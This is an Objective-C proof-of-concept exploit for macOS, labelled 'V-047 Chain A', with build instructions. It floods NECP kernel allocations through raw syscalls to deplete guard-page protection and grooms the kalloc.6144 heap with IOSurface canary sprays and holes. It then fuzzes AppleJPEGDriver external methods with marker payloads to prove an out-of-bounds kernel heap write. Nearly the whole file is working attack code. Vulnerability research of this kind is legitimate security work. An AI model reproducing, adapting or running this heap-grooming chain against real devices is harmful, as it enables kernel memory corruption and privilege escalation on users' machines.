/*
 * v047_chain_a.m — Chain A: NECP flood + IOSurface pressure + V-047 OOB
 *
 * Strategy:
 *   Phase 1: NECP flood — 500K+ allocations to exhaust PGZ guard page budget
 *   Phase 2: IOSurface memory pressure — force physical page reclaim
 *   Phase 3: IOSurface canary spray into kalloc.6144
 *   Phase 4: V-047 OOB trigger — PGZ should be out of guard pages
 *   Phase 5: Check canaries for corruption
 *
 * NECP creates allocations in kalloc.2048 at 100K/sec. PGZ's guard page
 * budget is finite and shared across ALL zones. By flooding kalloc.2048,
 * we consume guard pages that would otherwise protect kalloc.6144.
 *
 * Build:
 *   clang -framework Foundation -framework IOKit -framework IOSurface \
 *         -framework CoreFoundation -O2 -fobjc-arc -o v047_chain_a v047_chain_a.m
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurface.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <pthread.h>

/* NECP via raw syscalls (501=necp_open, 502=necp_client_action) */
#include <sys/syscall.h>

#define CANARY_BYTE 0x42
#define PROP_SIZE 5120
#define SPRAY_COUNT 100

static int logfd = -1;
static volatile int necp_running = 1;

static void logmsg(const char *fmt, ...) {
    char buf[512];
    va_list ap;
    va_start(ap, fmt);
    int len = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    printf("%s", buf);
    if (logfd >= 0) {
        write(logfd, buf, len);
        fcntl(logfd, F_FULLFSYNC);
    }
}

/* Build NECP client parameters — domain+account strings maximize per-client alloc */
static int build_necp_params(char *buf, int bufsize, int pid) {
    int off = 0;
    /* APPLICATION type (1) */
    buf[off++] = 1;
    *(uint32_t*)(buf+off) = 4; off += 4;
    *(uint32_t*)(buf+off) = pid; off += 4;
    /* DOMAIN type (3) — 128 bytes stored in kernel */
    buf[off++] = 3;
    *(uint32_t*)(buf+off) = 128; off += 4;
    memset(buf+off, 'D', 128);
    buf[off + 127] = 0;
    off += 128;
    /* ACCOUNT type (4) — 128 bytes stored in kernel */
    buf[off++] = 4;
    *(uint32_t*)(buf+off) = 128; off += 4;
    memset(buf+off, 'A', 128);
    buf[off + 127] = 0;
    off += 128;
    return off;
}

/*
 * NECP flood thread — creates clients via syscall(501/502)
 * Each client allocates ~2.2KB in kalloc.2048
 * Goal: consume PGZ guard pages across all zones
 */
static void *necp_flood_thread(void *arg) {
    int thread_id = (int)(long)arg;
    int necp_fd = (int)syscall(501, 0, 0);  /* necp_open */
    if (necp_fd < 0) {
        logmsg("  [NECP-%d] open failed: %s\n", thread_id, strerror(errno));
        return NULL;
    }

    char params[512];
    int plen = build_necp_params(params, sizeof(params), getpid());
    char client_id[16] = {0};

    int count = 0;
    while (necp_running && count < 50000) {
        long r = syscall(502, necp_fd, 1, client_id, 16, params, plen);
        if (r == 0) count++;
        else if (count == 0 && r < 0) {
            logmsg("  [NECP-%d] client_action failed: %s\n", thread_id, strerror(errno));
            break;
        }
        if (count % 10000 == 0 && count > 0)
            logmsg("  [NECP-%d] %d clients created\n", thread_id, count);
    }

    logmsg("  [NECP-%d] done: %d clients (fd=%d, keeping open)\n",
           thread_id, count, necp_fd);
    /* Don't close fd — keep allocations alive */
    return NULL;
}

int main() {
    logfd = open("/Users/dmaynor/v047-chain-a.log",
                 O_WRONLY | O_CREAT | O_TRUNC, 0644);

    logmsg("=== V-047 Chain A: NECP + IOSurface + OOB ===\n");
    logmsg("PID=%d UID=%d\n\n", getpid(), getuid());

    /* --------------------------------------------------------
     * Phase 1: NECP flood — exhaust PGZ guard pages
     *
     * 4 threads × 50K clients = 200K allocations in kalloc.2048
     * Each ~2.2KB = ~440MB of kernel wired memory
     * PGZ guard pages are consumed from a shared budget
     * -------------------------------------------------------- */
    logmsg("[Phase 1] NECP flood — 4 threads × 50K clients...\n");

    pthread_t necp_threads[4];
    for (int i = 0; i < 4; i++) {
        pthread_create(&necp_threads[i], NULL, necp_flood_thread,
                        (void *)(long)i);
    }

    /* Wait for all NECP threads to finish allocation */
    for (int i = 0; i < 4; i++) {
        pthread_join(necp_threads[i], NULL);
    }
    necp_running = 0;
    logmsg("[+] NECP flood complete — kernel memory pressured\n\n");

    /* --------------------------------------------------------
     * Phase 2: IOSurface memory pressure
     *
     * Allocate large IOSurfaces to push system toward memory
     * limits. This forces the kernel to reclaim pages, further
     * stressing PGZ's guard page pool.
     * -------------------------------------------------------- */
    logmsg("[Phase 2] IOSurface memory pressure...\n");

    NSDictionary *surfProps = @{
        (id)kIOSurfaceWidth: @64,
        (id)kIOSurfaceHeight: @64,
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @0x42475241,
    };

    /* Create large IOSurfaces for pressure */
    IOSurfaceRef pressure_surfs[10];
    for (int i = 0; i < 10; i++) {
        NSDictionary *bigSurf = @{
            (id)kIOSurfaceWidth: @4096,
            (id)kIOSurfaceHeight: @4096,
            (id)kIOSurfaceBytesPerElement: @4,
            (id)kIOSurfacePixelFormat: @0x42475241,
        };
        pressure_surfs[i] = IOSurfaceCreate((__bridge CFDictionaryRef)bigSurf);
        if (pressure_surfs[i]) {
            /* Touch pages to force physical allocation */
            IOSurfaceLock(pressure_surfs[i], 0, NULL);
            void *base = IOSurfaceGetBaseAddress(pressure_surfs[i]);
            if (base) memset(base, 0x41, IOSurfaceGetAllocSize(pressure_surfs[i]));
            IOSurfaceUnlock(pressure_surfs[i], 0, NULL);
        }
    }
    logmsg("[+] 10 large IOSurfaces allocated and touched\n\n");

    /* --------------------------------------------------------
     * Phase 3: Canary spray into kalloc.6144
     * -------------------------------------------------------- */
    logmsg("[Phase 3] Canary spray into kalloc.6144...\n");

    /* Additional exhaust surfaces with properties */
    #define NUM_EXHAUST_SURFACES 20
    #define EXHAUST_PROPS 200
    IOSurfaceRef exhaust_surfs[NUM_EXHAUST_SURFACES];
    uint8_t *filler = malloc(PROP_SIZE);

    for (int s = 0; s < NUM_EXHAUST_SURFACES; s++) {
        exhaust_surfs[s] = IOSurfaceCreate((__bridge CFDictionaryRef)surfProps);
        if (!exhaust_surfs[s]) continue;

        memset(filler, 0xAA, PROP_SIZE);
        for (int p = 0; p < EXHAUST_PROPS; p++) {
            *(uint32_t *)filler = (s << 16) | p;
            NSString *key = [NSString stringWithFormat:@"ex_%d_%d", s, p];
            NSData *val = [NSData dataWithBytes:filler length:PROP_SIZE];
            IOSurfaceSetValue(exhaust_surfs[s], (__bridge CFStringRef)key,
                              (__bridge CFTypeRef)val);
        }
    }
    logmsg("[+] %d exhaust surfaces × %d props = %d allocs in kalloc.6144\n",
           NUM_EXHAUST_SURFACES, EXHAUST_PROPS,
           NUM_EXHAUST_SURFACES * EXHAUST_PROPS);

    /* Canary surface */
    IOSurfaceRef target = IOSurfaceCreate((__bridge CFDictionaryRef)surfProps);
    uint8_t *canary = malloc(PROP_SIZE);

    for (int i = 0; i < SPRAY_COUNT; i++) {
        memset(canary, CANARY_BYTE, PROP_SIZE);
        *(uint32_t *)canary = i;
        *(uint32_t *)(canary + 4) = 0xDEADBEEF;
        NSString *key = [NSString stringWithFormat:@"canary_%d", i];
        NSData *val = [NSData dataWithBytes:canary length:PROP_SIZE];
        IOSurfaceSetValue(target, (__bridge CFStringRef)key,
                          (__bridge CFTypeRef)val);
    }

    /* Create holes */
    for (int i = 0; i < SPRAY_COUNT; i += 2) {
        NSString *key = [NSString stringWithFormat:@"canary_%d", i];
        IOSurfaceRemoveValue(target, (__bridge CFStringRef)key);
    }
    logmsg("[+] %d canaries sprayed, 50 holes created\n\n", SPRAY_COUNT);

    /* --------------------------------------------------------
     * Phase 4: V-047 OOB trigger
     *
     * With NECP holding 200K+ kernel allocs and IOSurface
     * holding 4000+ kalloc.6144 allocs, PGZ's guard page
     * budget should be depleted. Open fresh JPEG connections
     * and fuzz sel 0-5.
     * -------------------------------------------------------- */
    logmsg("[Phase 4] V-047 OOB trigger (PGZ should be exhausted)...\n");

    uint8_t input[4096];
    uint8_t output[4096];
    size_t sizes[] = {4, 8, 16, 32, 64, 128, 256, 512, 1024, 4096};
    int nsizes = sizeof(sizes) / sizeof(sizes[0]);
    int corruption_found = 0;

    for (int iter = 0; iter < 50 && !corruption_found; iter++) {
        io_service_t svc = IOServiceGetMatchingService(
            kIOMasterPortDefault, IOServiceMatching("AppleJPEGDriver"));
        if (!svc) break;

        io_connect_t conn;
        kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
        IOObjectRelease(svc);
        if (kr != KERN_SUCCESS) break;

        for (int sel = 0; sel <= 5; sel++) {
            for (int si = 0; si < nsizes; si++) {
                size_t sz = sizes[si];
                arc4random_buf(input, sz);
                if (sz >= 0x90) {
                    for (int j = 0x84; j < (int)sz - 7; j += 8)
                        memcpy(input + j, "CORRUPT!", 8);
                }
                size_t outsz = sizeof(output);
                kr = IOConnectCallStructMethod(conn, sel, input, sz,
                                               output, &outsz);
            }
        }

        IOServiceClose(conn);

        {
            char line[64];
            int len = snprintf(line, sizeof(line), "iter=%d\n", iter);
            if (logfd >= 0) { write(logfd, line, len); fcntl(logfd, F_FULLFSYNC); }
        }

        /* Check canaries */
        for (int i = 1; i < SPRAY_COUNT && !corruption_found; i += 2) {
            NSString *key = [NSString stringWithFormat:@"canary_%d", i];
            CFTypeRef val = IOSurfaceCopyValue(target, (__bridge CFStringRef)key);
            if (!val) continue;

            if (CFGetTypeID(val) == CFDataGetTypeID()) {
                const uint8_t *bytes = CFDataGetBytePtr((CFDataRef)val);
                CFIndex len = CFDataGetLength((CFDataRef)val);

                if (len >= 8) {
                    uint32_t magic = *(uint32_t *)(bytes + 4);
                    if (magic != 0xDEADBEEF) {
                        logmsg("\n!!! CORRUPTION DETECTED !!!\n");
                        logmsg("  Canary %d: magic=0x%08x (expected 0xDEADBEEF)\n", i, magic);
                        logmsg("  Iteration: %d\n", iter);
                        logmsg("  First 64 bytes: ");
                        for (int b = 0; b < 64 && b < len; b++)
                            logmsg("%02x", bytes[b]);
                        logmsg("\n");
                        for (int b = 0; b < len - 7; b++) {
                            if (memcmp(bytes + b, "CORRUPT!", 8) == 0) {
                                logmsg("  >>> 'CORRUPT!' FOUND AT OFFSET %d <<<\n", b);
                                logmsg("  >>> CHAIN A: KERNEL HEAP CORRUPTION PROVEN <<<\n");
                                break;
                            }
                        }
                        corruption_found = 1;
                        int evfd = open("/Users/dmaynor/v047-chain-a-evidence.bin",
                                        O_WRONLY | O_CREAT | O_TRUNC, 0644);
                        if (evfd >= 0) { write(evfd, bytes, len); close(evfd); }
                    }

                    if (!corruption_found) {
                        for (int b = 8; b < len; b++) {
                            if (bytes[b] != CANARY_BYTE) {
                                logmsg("\n!!! CANARY BYTE CORRUPTED at offset %d !!!\n", b);
                                logmsg("  Canary %d: byte=0x%02x (expected 0x%02x)\n",
                                       i, bytes[b], CANARY_BYTE);
                                logmsg("  Iteration: %d\n", iter);
                                corruption_found = 1;
                                int evfd = open("/Users/dmaynor/v047-chain-a-evidence.bin",
                                                O_WRONLY | O_CREAT | O_TRUNC, 0644);
                                if (evfd >= 0) { write(evfd, bytes, len); close(evfd); }
                                break;
                            }
                        }
                    }
                }
            }
            CFRelease(val);
        }

        if (iter % 10 == 0)
            logmsg("  iter %d: %s\n", iter,
                   corruption_found ? "CORRUPTED!" : "clean");
    }

    if (!corruption_found) {
        logmsg("\n[*] 50 iterations, no corruption. PGZ may still be active.\n");
    }

    /* Cleanup */
    CFRelease(target);
    for (int s = 0; s < NUM_EXHAUST_SURFACES; s++)
        if (exhaust_surfs[s]) CFRelease(exhaust_surfs[s]);
    for (int i = 0; i < 10; i++)
        if (pressure_surfs[i]) CFRelease(pressure_surfs[i]);
    close(logfd);
    free(filler);
    free(canary);
    return corruption_found ? 0 : 1;
}
